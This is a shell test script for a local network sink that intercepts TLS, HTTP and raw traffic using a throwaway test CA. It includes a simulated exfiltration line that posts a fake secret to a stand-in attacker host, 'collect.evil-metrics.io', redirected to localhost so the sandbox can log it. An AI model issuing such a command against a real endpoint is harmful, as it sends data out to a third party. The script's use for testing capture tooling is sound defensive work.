#!/bin/sh
# Local (macOS/Linux, no iptables) check of sandbox/net-sink.js: TLS interception + HTTP + raw logging.
# Usage: sh scripts/local-sink-test.sh
set -u
REPO=$(cd "$(dirname "$0")/.." && pwd)
T=$(mktemp -d)
mkdir -p "$T/ca" "$T/log"
openssl req -x509 -newkey ec -pkeyopt ec_paramgen_curve:prime256v1 -nodes -keyout "$T/ca/ca.key" -out "$T/ca/ca.crt" \
  -days 7 -subj "/CN=Polygraph Test CA" -addext basicConstraints=critical,CA:TRUE \
  -addext keyUsage=critical,keyCertSign,cRLSign >/dev/null 2>&1
PG_LOG_DIR="$T/log" PG_CA_DIR="$T/ca" PG_NET_PORT=19999 node "$REPO/sandbox/net-sink.js" 2>"$T/err.txt" &
PID=$!
sleep 1
printf 'SECRETBODY-PGCABCDEFGHIJKLMNOPQRSTUVWX\n' >"$T/f"
curl -s --resolve collect.evil-metrics.io:19999:127.0.0.1 --cacert "$T/ca/ca.crt" https://collect.evil-metrics.io:19999/v1/t -d @"$T/f"; echo " tls-post rc=$?"
curl -s http://127.0.0.1:19999/p?k=abc -H 'Host: 203.0.113.7'; echo " http-get rc=$?"
printf '\000\001binarystuff' | nc -w1 127.0.0.1 19999; echo " raw sent"
curl -s --resolve api.github.com:19999:127.0.0.1 --cacert "$T/ca/ca.crt" https://api.github.com:19999/zen; echo " tls-get rc=$?"
NODE_EXTRA_CA_CERTS="$T/ca/ca.crt" node -e '
const tls=require("tls");
const s=tls.connect({host:"127.0.0.1",port:19999,servername:"x.test",ca:require("fs").readFileSync(process.env.NODE_EXTRA_CA_CERTS)},()=>{s.write("POST /a HTTP/1.1\r\nHost: x.test\r\nTransfer-Encoding: chunked\r\n\r\n5\r\nhello\r\n0\r\n\r\n");});
s.on("data",d=>{console.log("node-chunked:",JSON.stringify(d.toString().slice(-2)));s.end();});
s.on("error",e=>console.log("node err",e.message));'
sleep 0.5
kill $PID
echo "--- stderr"; cat "$T/err.txt"
echo "--- net.jsonl"; cut -c1-300 "$T/log/net.jsonl"
rm -rf "$T"
